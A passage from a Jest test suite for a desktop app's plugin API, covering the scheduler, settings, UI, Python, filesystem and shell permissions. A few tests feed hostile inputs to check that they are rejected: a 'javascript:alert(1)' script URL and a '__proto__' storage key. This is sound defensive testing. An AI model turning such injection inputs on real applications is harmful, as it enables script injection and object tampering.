        expect(filter(pluginTask({ type: "chat" }))).toBe(false)
      })

      it("rejects an empty event type and a non-object payload", async () => {
        await expect(api().emitEvent("")).rejects.toThrow(/eventType/)
        await expect(api().emitEvent("x", "nope" as never)).rejects.toThrow(/payload/)
        expect(engine.fireEventTasks).not.toHaveBeenCalled()
      })
    })

    describe("onExecution", () => {
      const flush = async () => {
        for (let index = 0; index < 5; index += 1) await Promise.resolve()
      }

      it("delivers this plugin's executions only, with their phase", async () => {
        const events: unknown[] = []
        const dispose = api().onExecution((event) => events.push(event))
        await flush()
        expect(mockSubscribeToTaskExecutions).toHaveBeenCalledTimes(1)
        const publish = mockSubscribeToTaskExecutions.mock.calls[0][0]

        publish({ task: pluginTask(), execution: execution({ status: "running" }) })
        publish({ task: pluginTask(), execution: execution({ status: "failed", error: "x" }) })
        publish({
          task: pluginTask({ payload: { pluginId: "another-plugin", handler: "h" } }),
          execution: execution({ status: "running" }),
        })
        publish({ task: pluginTask({ type: "chat" }), execution: execution() })
        publish({ task: pluginTask(), execution: execution({ status: "pending" }) })

        expect(events).toEqual([
          expect.objectContaining({
            phase: "started",
            taskId: "plugin-task-1",
            handler: "heartbeat",
            execution: expect.objectContaining({ status: "running" }),
          }),
          expect.objectContaining({ phase: "failed" }),
        ])

        dispose()
        expect(mockUnsubscribeExecutions).toHaveBeenCalledTimes(1)
      })

      it("reports an async listener failure without losing subsequent executions", async () => {
        const { recordSilentFailure } = jest.requireMock("../contracts/diagnostics-store") as {
          recordSilentFailure: jest.Mock
        }
        const error = new Error("execution observer rejected")
        const listener = jest.fn()
        const dispose = api().onExecution(listener)
        try {
          await flush()
          const publish = mockSubscribeToTaskExecutions.mock.calls[0][0]
          const rejected = Promise.reject(error)
          listener.mockReturnValueOnce(rejected)
          const dispatched = publish({
            task: pluginTask(),
            execution: execution({ status: "running" }),
          })
          publish({ task: pluginTask(), execution: execution({ status: "completed" }) })
          expect(listener).toHaveBeenCalledTimes(2)
          await expect(rejected).rejects.toBe(error)
          await dispatched
          expect(recordSilentFailure).toHaveBeenCalledWith(
            expect.any(String),
            expect.objectContaining({ site: "scheduler.onExecution" }),
            error
          )
        } finally {
          dispose()
        }
      })

      it("never subscribes when disposed before the engine loaded", async () => {
        const dispose = api().onExecution(() => undefined)
        dispose()
        await flush()
        expect(mockSubscribeToTaskExecutions).not.toHaveBeenCalled()
      })

      it("is removed with the plugin's lifecycle scope", async () => {
        const scope = new PluginDisposableScope("test-plugin")
        const manager = {
          ...mockManager,
          getPluginDisposableScope: () => scope,
        } as unknown as PluginManager
        const context = createFullPluginContext(schedulerPlugin(), manager)
        context.scheduler.onExecution(() => undefined)
        await flush()
        expect(mockSubscribeToTaskExecutions).toHaveBeenCalledTimes(1)

        await scope.dispose()
        expect(mockUnsubscribeExecutions).toHaveBeenCalledTimes(1)
      })
    })

    describe("previewTrigger", () => {
      it("projects cron and interval fire times in order", async () => {
        const cron = await api().previewTrigger({ type: "cron", expression: "0 9 * * *" }, 3)
        expect(cron).toHaveLength(3)
        expect(cron[1].getTime() - cron[0].getTime()).toBe(24 * 60 * 60 * 1000)

        const before = Date.now()
        const interval = await api().previewTrigger({ type: "interval", seconds: 60 }, 2)
        expect(interval[0].getTime()).toBeGreaterThanOrEqual(before + 60_000)
        expect(interval[1].getTime() - interval[0].getTime()).toBe(60_000)
      })

      it("starts with now for a startImmediately interval", async () => {
        const before = Date.now()
        const runs = await api().previewTrigger(
          { type: "interval", seconds: 60, startImmediately: true },
          3
        )
        expect(runs).toHaveLength(3)
        expect(runs[0].getTime() - before).toBeLessThan(1000)
        expect(runs[1].getTime() - runs[0].getTime()).toBe(60_000)
      })

      it("has nothing to project for an event trigger", async () => {
        await expect(api().previewTrigger({ type: "event", eventType: "x" })).resolves.toEqual([])
      })

      it("rejects an invalid cron with the validator's message, and a bad count", async () => {
        await expect(
          api().previewTrigger({ type: "cron", expression: "not a cron" })
        ).rejects.toThrow(/cron/i)
        await expect(api().previewTrigger({ type: "interval", seconds: 60 }, 0)).rejects.toThrow(
          /count/
        )
        await expect(api().previewTrigger({ type: "interval", seconds: 60 }, 101)).rejects.toThrow(
          /at most 100/
        )
      })
    })
  })

  it("should create context with plugin path", () => {
    const plugin = createMockPlugin()
    const context = createPluginContext(plugin, mockManager)

    expect(context.pluginPath).toBe("/plugins/test-plugin")
  })

  it("should create context with config", () => {
    const config = { setting1: "value1", setting2: 42 }
    const plugin = createMockPlugin({ config })
    const context = createPluginContext(plugin, mockManager)

    expect(context.config).toEqual(config)
  })

  describe("logger", () => {
    it("should have debug method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.logger.debug).toBe("function")
    })

    it("should have info method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.logger.info).toBe("function")
    })

    it("should have warn method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.logger.warn).toBe("function")
    })

    it("should have error method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.logger.error).toBe("function")
    })

    it("should log with plugin prefix", () => {
      const consoleSpy = jest.spyOn(console, "info").mockImplementation()
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      context.logger.info("Test message")

      expect(consoleSpy).toHaveBeenCalled()

      consoleSpy.mockRestore()
    })
  })

  describe("storage", () => {
    it("should have get method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.storage.get).toBe("function")
    })

    it("should have set method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.storage.set).toBe("function")
    })

    it("should have delete method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.storage.delete).toBe("function")
    })

    it("should have keys method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.storage.keys).toBe("function")
    })

    it("should have clear method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.storage.clear).toBe("function")
    })
  })

  describe("events", () => {
    it("should have on method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.events.on).toBe("function")
    })

    it("should have off method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.events.off).toBe("function")
    })

    it("should have emit method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.events.emit).toBe("function")
    })

    it("should have once method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.events.once).toBe("function")
    })

    it("should return unsubscribe function from on", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      const unsubscribe = context.events.on("test-event", () => {})
      expect(typeof unsubscribe).toBe("function")
    })
  })

  describe("ui", () => {
    beforeEach(() => {
      getPermissionGuard().grant("test-plugin", "extension:ui", { grantedBy: "user" })
      getPermissionGuard().grant("test-plugin", "notification", { grantedBy: "user" })
    })

    it("refuses ui dialogs, navigation, and notifications without required permissions", async () => {
      const unpriv = createPluginContext(
        createMockPlugin({ manifest: { ...mockManifest, id: "ui-unpriv" } }),
        mockManager
      )
      expect(() => unpriv.ui.navigate("/settings")).toThrow(PermissionError)
      expect(() => unpriv.ui.showDialog({ title: "Hi", content: "x" })).toThrow(PermissionError)
      expect(() => unpriv.ui.showInputDialog({ title: "Hi" })).toThrow(PermissionError)
      expect(() => unpriv.ui.showConfirmDialog({ title: "Hi", message: "x" })).toThrow(
        PermissionError
      )
      await expect(unpriv.ui.showNotification({ title: "Hi" })).rejects.toThrow(PermissionError)
    })

    it("should have showNotification method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.ui.showNotification).toBe("function")
    })

    it("should have showToast method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.ui.showToast).toBe("function")
    })

    it("should have showDialog method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.ui.showDialog).toBe("function")
    })

    it("should map legacy message notifications onto the native body payload", async () => {
      mockIsTauri.mockReturnValue(true)
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      const invokeMock = invoke as jest.Mock

      await context.ui.showNotification({
        title: "Reminder",
        message: "Workspace SDK linked",
        type: "success",
      })

      expect(invokeMock).toHaveBeenCalledWith("plugin_show_notification", {
        args: {
          title: "Reminder",
          body: "Workspace SDK linked",
          icon: undefined,
        },
      })
    })

    it("should nest the notification payload under the args parameter name", async () => {
      mockIsTauri.mockReturnValue(true)
      // `plugin_show_notification(app, args: ShowNotificationArgs)` takes one
      // struct parameter; Tauri resolves it by parameter name. A flat payload
      // leaves `args` absent, so the required `title` fails to deserialize and
      // the notification never fires — silently, because the call site catches.
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      const invokeMock = invoke as jest.Mock

      await context.ui.showNotification({ title: "Build finished", body: "3 plugins loaded" })

      const lastCall = invokeMock.mock.calls[invokeMock.mock.calls.length - 1]
      expect(lastCall[0]).toBe("plugin_show_notification")
      // The whole point: `args` is the only top-level key. A flat payload would
      // also satisfy a loose `objectContaining` check, so assert the keys.
      expect(Object.keys(lastCall[1])).toEqual(["args"])
      expect(lastCall[1].args).toEqual({
        title: "Build finished",
        body: "3 plugins loaded",
        icon: undefined,
      })
    })

    it("should route showNotification failures through recordSilentFailure", async () => {
      mockIsTauri.mockReturnValue(true)
      const { recordSilentFailure } = jest.requireMock("../contracts/diagnostics-store") as {
        recordSilentFailure: jest.Mock
      }
      recordSilentFailure.mockClear()

      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      const invokeMock = invoke as jest.Mock
      invokeMock.mockRejectedValueOnce(new Error("backend missing"))

      await context.ui.showNotification({ title: "x" })

      expect(recordSilentFailure).toHaveBeenCalledWith(
        plugin.manifest.id,
        expect.objectContaining({
          site: "ui.showNotification",
          message: "Failed to show notification",
        }),
        expect.any(Error)
      )
    })

    it("routes showToast to the matching sonner variant", () => {
      const { toast } = jest.requireMock("sonner") as {
        toast: { success: jest.Mock; error: jest.Mock; warning: jest.Mock; info: jest.Mock }
      }
      const context = createPluginContext(createMockPlugin(), mockManager)

      context.ui.showToast("done", "success")
      context.ui.showToast("boom", "error")
      context.ui.showToast("careful", "warning")
      context.ui.showToast("fyi")

      expect(toast.success).toHaveBeenCalledWith("done")
      expect(toast.error).toHaveBeenCalledWith("boom")
      expect(toast.warning).toHaveBeenCalledWith("careful")
      expect(toast.info).toHaveBeenCalledWith("fyi")
    })

    it("showConfirmDialog pushes a modal entry and resolves when settled", async () => {
      usePluginModalStore.getState().closeAll()

      const context = createPluginContext(createMockPlugin(), mockManager)
      const pending = context.ui.showConfirmDialog({ title: "t", message: "m" })

      const entries = usePluginModalStore.getState().stack
      expect(entries).toHaveLength(1)
      const settle = (entries[0].args as { settle: (v: boolean) => void }).settle
      settle(true)

      await expect(pending).resolves.toBe(true)
    })

    it("renders the deferred confirmation dialog and resolves its action", async () => {
      usePluginModalStore.getState().closeAll()
      const context = createPluginContext(createMockPlugin(), mockManager)
      const pending = context.ui.showConfirmDialog({
        title: "Lazy confirmation",
        message: "Continue?",
      })
      const entry = usePluginModalStore.getState().stack[0]
      const mounted = render(
        createElement(
          Dialog,
          { open: true },
          createElement(
            DialogContent,
            null,
            createElement(entry.component, {
              modalId: entry.modalId,
              args: entry.args,
              onClose: () => usePluginModalStore.getState().close(entry.modalId),
            })
          )
        )
      )
      try {
        expect(
          await screen.findByRole("heading", { name: "Lazy confirmation" })
        ).toBeInTheDocument()
        fireEvent.click(screen.getByRole("button", { name: "Confirm" }))
        await expect(pending).resolves.toBe(true)
        expect(usePluginModalStore.getState().stack).toHaveLength(0)
      } finally {
        mounted.unmount()
      }
    })

    it("settles dismissal when a dialog closes before its lazy component mounts", async () => {
      usePluginModalStore.getState().closeAll()
      const context = createPluginContext(createMockPlugin(), mockManager)
      const pending = context.ui.showConfirmDialog({ title: "Before paint", message: "Continue?" })
      const entry = usePluginModalStore.getState().stack[0]
      usePluginModalStore.getState().close(entry.modalId)
      await expect(pending).resolves.toBe(false)
    })

    describe("openViewContainer", () => {
      beforeEach(() => {
        resetPermissionGuard()
        __resetViewContainersForTesting()
        useUIStore.getState().setSelectedGuild({ kind: "dm" })
      })
      afterEach(() => __resetViewContainersForTesting())

      it("opens the plugin's own panel container through the governed full context", async () => {
        getPermissionGuard().registerPlugin("test-plugin", ["extension:ui"])
        registerViewContainer(
          { id: "report", title: "Report", location: "panel" },
          { pluginId: "test-plugin" }
        )
        const context = createFullPluginContext(createMockPlugin(), mockManager)

        await context.ui.openViewContainer("report")

        expect(useUIStore.getState().selectedGuild).toEqual({
          kind: "plugin-view",
          containerId: "test-plugin:report",
        })
      })

      it("rejects without extension:ui and leaves the shell alone", async () => {
        getPermissionGuard().registerPlugin("test-plugin", [])
        registerViewContainer({ id: "report", title: "Report" }, { pluginId: "test-plugin" })
        const context = createPluginContext(createMockPlugin(), mockManager)

        await expect(context.ui.openViewContainer("report")).rejects.toBeInstanceOf(PermissionError)
        expect(useUIStore.getState().selectedGuild).toEqual({ kind: "dm" })
      })

      it("rejects another plugin's container", async () => {
        getPermissionGuard().registerPlugin("test-plugin", ["extension:ui"])
        registerViewContainer({ id: "x", title: "X" }, { pluginId: "other-plugin" })
        const context = createPluginContext(createMockPlugin(), mockManager)

        await expect(context.ui.openViewContainer("other-plugin:x")).rejects.toMatchObject({
          code: "foreign",
        })
      })
    })

    describe("openExternalUrl", () => {
      it("opens https and manifest-declared schemes while rejecting undeclared or dangerous schemes", async () => {
        const openSpy = jest.spyOn(window, "open").mockImplementation(() => null)
        try {
          const plugin = createMockPlugin({
            manifest: {
              ...createMockPlugin().manifest,
              allowedExternalSchemes: ["feishu"],
            },
          })
          const context = createPluginContext(plugin, mockManager)
          await expect(context.ui.openExternalUrl("https://vc.feishu.cn/j/123")).resolves.toBe(true)
          expect(openSpy).toHaveBeenCalledWith(
            "https://vc.feishu.cn/j/123",
            "_blank",
            "noopener,noreferrer"
          )
          await expect(
            context.ui.openExternalUrl("feishu://applink.feishu.cn/client/vc/join")
          ).resolves.toBe(true)
          await expect(context.ui.openExternalUrl("zoommtg://zoom.us/join")).rejects.toThrow(
            /not allowed/i
          )
          await expect(context.ui.openExternalUrl("javascript:alert(1)")).rejects.toThrow(
            /not allowed/i
          )
        } finally {
          openSpy.mockRestore()
        }
      })
    })
  })

  describe("a2ui", () => {
    it("should have createSurface method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.a2ui.createSurface).toBe("function")
    })

    it("should have deleteSurface method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.a2ui.deleteSurface).toBe("function")
    })

    it("should have updateComponents method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.a2ui.updateComponents).toBe("function")
    })

    it("should have registerComponent method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.a2ui.registerComponent).toBe("function")
    })

    it("marks a surface renderable through the protocol's own surfaceReady message", () => {
      // Without this a plugin could push a complete component tree and still
      // only ever render a spinner: surfaces are created `ready: false` and
      // nothing else in the plugin API flips it.
      getPermissionGuard().grant("test-plugin", "extension:ui", { grantedBy: "user" })
      a2uiStoreState.processMessage.mockClear()
      const context = createPluginContext(createMockPlugin(), mockManager)

      context.a2ui.createSurface("wiki:doc-1", "panel")
      context.a2ui.updateComponents("wiki:doc-1", [
        { id: "root", component: "Markdown", content: "# Hi" },
      ] as never)
      context.a2ui.setReady("wiki:doc-1")

      expect(a2uiStoreState.createSurface).toHaveBeenCalledWith("wiki:doc-1", "panel", undefined)
      expect(a2uiStoreState.processMessage.mock.calls.map(([message]) => message)).toEqual([
        {
          type: "updateComponents",
          surfaceId: "wiki:doc-1",
          components: [{ id: "root", component: "Markdown", content: "# Hi" }],
        },
        { type: "surfaceReady", surfaceId: "wiki:doc-1" },
      ])
    })
  })

  describe("agent", () => {
    it("should have registerTool method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.agent.registerTool).toBe("function")
    })

    it("should have unregisterTool method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.agent.unregisterTool).toBe("function")
    })

    it("should have registerMode method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.agent.registerMode).toBe("function")
    })

    it("should have unregisterMode method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(typeof context.agent.unregisterMode).toBe("function")
    })
  })

  describe("settings", () => {
    beforeEach(() => {
      localStorage.clear()
      getPermissionGuard().grant("test-plugin", "settings:read", { grantedBy: "user" })
      getPermissionGuard().grant("test-plugin", "settings:write", { grantedBy: "user" })
    })

    it("should have get / set / onChange methods", () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      expect(typeof context.settings.get).toBe("function")
      expect(typeof context.settings.set).toBe("function")
      expect(typeof context.settings.onChange).toBe("function")
    })

    it("stores only own keys, including special property names", async () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      for (const api of [context.settings, context.storage]) {
        expect(await api.get("toString")).toBeUndefined()
        await api.set("__proto__", 1)
        expect(await api.get("__proto__")).toBe(1)
      }
    })
    it("round-trips a set value through get", () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      context.settings.set("theme", "dark")
      expect(context.settings.get<string>("theme")).toBe("dark")
    })

    it("uses the same account-scoped preference key as data management", async () => {
      const { pluginSettingsStorageKey } = await import("../api/storage-api")
      const { getActiveAccountId } = await import("@/lib/accounts/active-account-id")
      const context = createPluginContext(createMockPlugin(), mockManager)
      context.settings.set("theme", "dark")
      const key = pluginSettingsStorageKey(getActiveAccountId(), "test-plugin")
      expect(JSON.parse(localStorage.getItem(key)!)).toEqual({ theme: "dark" })
      localStorage.removeItem(key)
      expect(context.settings.get("theme")).toBeUndefined()
    })

    it("says so when the saved settings cannot be read, and leaves them alone (S09)", async () => {
      const { pluginSettingsStorageKey } = await import("../api/storage-api")
      const { getActiveAccountId } = await import("@/lib/accounts/active-account-id")
      const context = createPluginContext(createMockPlugin(), mockManager)
      const key = pluginSettingsStorageKey(getActiveAccountId(), "test-plugin")
      const changed = jest.fn()
      context.settings.onChange("theme", changed)
      for (const damaged of ['{"theme":"dark","lang', "null", "[]"]) {
        localStorage.setItem(key, damaged)
        expect(() => context.settings.get("theme")).toThrow("cannot be read")
        expect(() => context.settings.set("theme", "light")).toThrow("cannot be read")
        expect(localStorage.getItem(key)).toBe(damaged)
      }
      expect(changed).not.toHaveBeenCalled()
    })

    it("fails a write the storage refuses, telling no listener (S09)", () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      context.settings.set("theme", "dark")
      const changed = jest.fn()
      context.settings.onChange("theme", changed)
      const full = jest.spyOn(Storage.prototype, "setItem").mockImplementation(() => {
        throw new DOMException("full", "QuotaExceededError")
      })
      try {
        expect(() => context.settings.set("theme", "light")).toThrow("full")
      } finally {
        full.mockRestore()
      }
      expect(changed).not.toHaveBeenCalled()
      expect(context.settings.get("theme")).toBe("dark")
    })

    it("persists across a fresh context instance (reload simulation)", () => {
      const first = createPluginContext(createMockPlugin(), mockManager)
      first.settings.set("count", 7)
      // A new context (e.g. after reload) must read the persisted value.
      const second = createPluginContext(createMockPlugin(), mockManager)
      expect(second.settings.get<number>("count")).toBe(7)
    })

    it("returns undefined for an unknown key", () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      expect(context.settings.get("missing")).toBeUndefined()
    })

    it("fires onChange listeners on a real write", () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      const handler = jest.fn()
      context.settings.onChange("lang", handler)
      context.settings.set("lang", "zh-CN")
      expect(handler).toHaveBeenCalledWith("zh-CN")
    })

    it("stops firing after the onChange disposer runs", () => {
      const context = createPluginContext(createMockPlugin(), mockManager)
      const handler = jest.fn()
      const dispose = context.settings.onChange("lang", handler)
      dispose()
      context.settings.set("lang", "en")
      expect(handler).not.toHaveBeenCalled()
    })

    it("isolates settings between two plugin ids", () => {
      getPermissionGuard().registerPlugin("other-plugin", ["settings:read", "settings:write"])
      const a = createPluginContext(createMockPlugin(), mockManager)
      const bPlugin = createMockPlugin({
        manifest: { ...mockManifest, id: "other-plugin" },
      })
      const b = createPluginContext(bPlugin, mockManager)
      a.settings.set("shared", "from-a")
      expect(b.settings.get("shared")).toBeUndefined()
    })

    it("enforces settings:read and settings:write permissions", () => {
      const unprivileged = createMockPlugin({
        manifest: { ...mockManifest, id: "no-settings-perm" },
      })
      const ctx = createPluginContext(unprivileged, mockManager)
      expect(() => ctx.settings.get("k")).toThrow(PermissionError)
      expect(() => ctx.settings.set("k", "v")).toThrow(PermissionError)
    })

    it("tolerates corrupt persisted JSON (get returns undefined)", () => {
      localStorage.setItem("cognia-plugin-settings:default:test-plugin", "{not json")
      const context = createPluginContext(createMockPlugin(), mockManager)
      expect(context.settings.get("anything")).toBeUndefined()
    })
  })

  describe("python api", () => {
    beforeEach(() => {
      getPermissionGuard().grant("test-plugin", "python:execute", { grantedBy: "user" })
    })

    it("should not have python api for frontend plugins", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)
      expect(context.python).toBeUndefined()
    })

    it("should have python api for hybrid plugins", () => {
      const hybridManifest = { ...mockManifest, type: "hybrid" as const }
      const plugin = createMockPlugin({ manifest: hybridManifest })
      const context = createPluginContext(plugin, mockManager)
      expect(context.python).toBeDefined()
      expect(typeof context.python?.call).toBe("function")
      expect(typeof context.python?.eval).toBe("function")
    })

    it("should have python api for python plugins", () => {
      const pythonManifest = { ...mockManifest, type: "python" as const }
      const plugin = createMockPlugin({ manifest: pythonManifest })
      const context = createPluginContext(plugin, mockManager)
      expect(context.python).toBeDefined()
    })

    it("routes every python operation through the generation-aware manager", async () => {
      const plugin = createMockPlugin({
        manifest: { ...mockManifest, type: "python" as const },
      })
      const context = createPluginContext(plugin, mockManager)
      const manager = mockManager as unknown as {
        callPythonFunction: jest.Mock
        evalPython: jest.Mock
        importPythonModule: jest.Mock
        callPythonModule: jest.Mock
        getPythonModuleAttribute: jest.Mock
      }
      manager.callPythonFunction.mockResolvedValueOnce(3)
      manager.evalPython.mockResolvedValueOnce(4)
      manager.importPythonModule.mockResolvedValueOnce(undefined)
      manager.callPythonModule.mockResolvedValueOnce(5)
      manager.getPythonModuleAttribute.mockResolvedValueOnce("value")

      await expect(context.python!.call("sum", 1, 2)).resolves.toBe(3)
      await expect(context.python!.eval("x + 1", { x: 3 })).resolves.toBe(4)
      const pythonModule = await context.python!.import("demo")
      await expect(pythonModule.call("run", 5)).resolves.toBe(5)
      await expect(pythonModule.getattr("name")).resolves.toBe("value")

      expect(manager.callPythonFunction).toHaveBeenCalledWith(plugin.manifest.id, "sum", [1, 2])
      expect(manager.evalPython).toHaveBeenCalledWith(plugin.manifest.id, "x + 1", { x: 3 })
      expect(manager.importPythonModule).toHaveBeenCalledWith(plugin.manifest.id, "demo")
      expect(manager.callPythonModule).toHaveBeenCalledWith(plugin.manifest.id, "demo", "run", [5])
      expect(manager.getPythonModuleAttribute).toHaveBeenCalledWith(
        plugin.manifest.id,
        "demo",
        "name"
      )
    })

    it("routes python.import failures through recordSilentFailure (ADR 0016 T1)", async () => {
      const { recordSilentFailure } = jest.requireMock("../contracts/diagnostics-store") as {
        recordSilentFailure: jest.Mock
      }
      recordSilentFailure.mockClear()

      const hybridManifest = { ...mockManifest, type: "hybrid" as const }
      const plugin = createMockPlugin({ manifest: hybridManifest })
      const context = createPluginContext(plugin, mockManager)
      const importPythonModule = mockManager.importPythonModule as jest.Mock
      importPythonModule.mockRejectedValueOnce(new Error("python runtime missing"))

      await expect(context.python!.import("os")).rejects.toThrow("python runtime missing")

      expect(recordSilentFailure).toHaveBeenCalledWith(
        plugin.manifest.id,
        expect.objectContaining({
          site: "python.import",
          message: expect.stringContaining("os"),
        }),
        expect.any(Error)
      )
      const ctxArg = recordSilentFailure.mock.calls[0][1] as { expected: boolean }
      expect(ctxArg.expected).toBe(false)
    })
  })

  describe("network api", () => {
    it("should have all HTTP methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.network.get).toBe("function")
      expect(typeof context.network.post).toBe("function")
      expect(typeof context.network.put).toBe("function")
      expect(typeof context.network.delete).toBe("function")
      expect(typeof context.network.patch).toBe("function")
      expect(typeof context.network.fetch).toBe("function")
    })

    it("should have download and upload methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.network.download).toBe("function")
      expect(typeof context.network.upload).toBe("function")
    })
  })

  describe("filesystem api", () => {
    it("should have read methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.fs.readText).toBe("function")
      expect(typeof context.fs.readBinary).toBe("function")
      expect(typeof context.fs.readJson).toBe("function")
      expect(typeof context.fs.readDir).toBe("function")
    })

    it("should have write methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.fs.writeText).toBe("function")
      expect(typeof context.fs.writeBinary).toBe("function")
      expect(typeof context.fs.writeJson).toBe("function")
      expect(typeof context.fs.appendText).toBe("function")
    })

    it("should have file operation methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.fs.exists).toBe("function")
      expect(typeof context.fs.mkdir).toBe("function")
      expect(typeof context.fs.remove).toBe("function")
      expect(typeof context.fs.copy).toBe("function")
      expect(typeof context.fs.move).toBe("function")
      expect(typeof context.fs.stat).toBe("function")
      expect(typeof context.fs.watch).toBe("function")
    })

    it("should have directory getters", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.fs.getDataDir).toBe("function")
      expect(typeof context.fs.getCacheDir).toBe("function")
      expect(typeof context.fs.getTempDir).toBe("function")

      expect(context.fs.getDataDir()).toContain("test-plugin")
      expect(context.fs.getCacheDir()).toContain("test-plugin")
    })
  })

  describe("clipboard api", () => {
    it("should have text methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.clipboard.readText).toBe("function")
      expect(typeof context.clipboard.writeText).toBe("function")
      expect(typeof context.clipboard.hasText).toBe("function")
    })

    it("should have image methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.clipboard.readImage).toBe("function")
      expect(typeof context.clipboard.writeImage).toBe("function")
      expect(typeof context.clipboard.hasImage).toBe("function")
    })

    it("should have clear method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.clipboard.clear).toBe("function")
    })
  })

  describe("shell api", () => {
    it("should have execute method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.shell.execute).toBe("function")
    })

    it("should have spawn method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.shell.spawn).toBe("function")
    })

    it("should have open methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.shell.open).toBe("function")
      expect(typeof context.shell.showInFolder).toBe("function")
    })

    it("exposes the negotiated process capability without bypassing the permission grant", () => {
      const win = window as unknown as Record<string, unknown>
      win.__TAURI_INTERNALS__ = {}
      try {
        const plugin = createMockPlugin({
          manifest: { ...mockManifest, id: "no-spawn-plugin", shellCommands: ["formatter"] },
        })
        const context = createFullPluginContext(plugin, mockManager, { shellSpawn: true })
        expect(context.capabilities.shellSpawn).toBe(true)
        expect(() => context.shell.spawn("formatter")).toThrow(/permission|process:spawn/i)
      } finally {
        delete win.__TAURI_INTERNALS__
      }
    })

    it("spawn() throws instead of returning a fake pid-0 ChildProcess", () => {
      getPermissionGuard().grant("test-plugin", "process:spawn", { grantedBy: "user" })
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(() => context.shell.spawn("ls", ["-la"])).toThrow(/not supported/i)
    })
  })

  describe("database api", () => {
    it("should have query methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.db.query).toBe("function")
      expect(typeof context.db.execute).toBe("function")
    })

    it("should have transaction method", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.db.transaction).toBe("function")
    })

    it("should have table methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.db.createTable).toBe("function")
      expect(typeof context.db.dropTable).toBe("function")
      expect(typeof context.db.tableExists).toBe("function")
    })
  })

  describe("shortcuts api", () => {
    it("should have register methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.shortcuts.register).toBe("function")
      expect(typeof context.shortcuts.registerMany).toBe("function")
    })

    it("should have utility methods", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(typeof context.shortcuts.isAvailable).toBe("function")
      expect(typeof context.shortcuts.getRegistered).toBe("function")
    })

    it("should track registered shortcuts", () => {
      const plugin = createMockPlugin()
      const context = createPluginContext(plugin, mockManager)

      expect(context.shortcuts.getRegistered()).toEqual([])
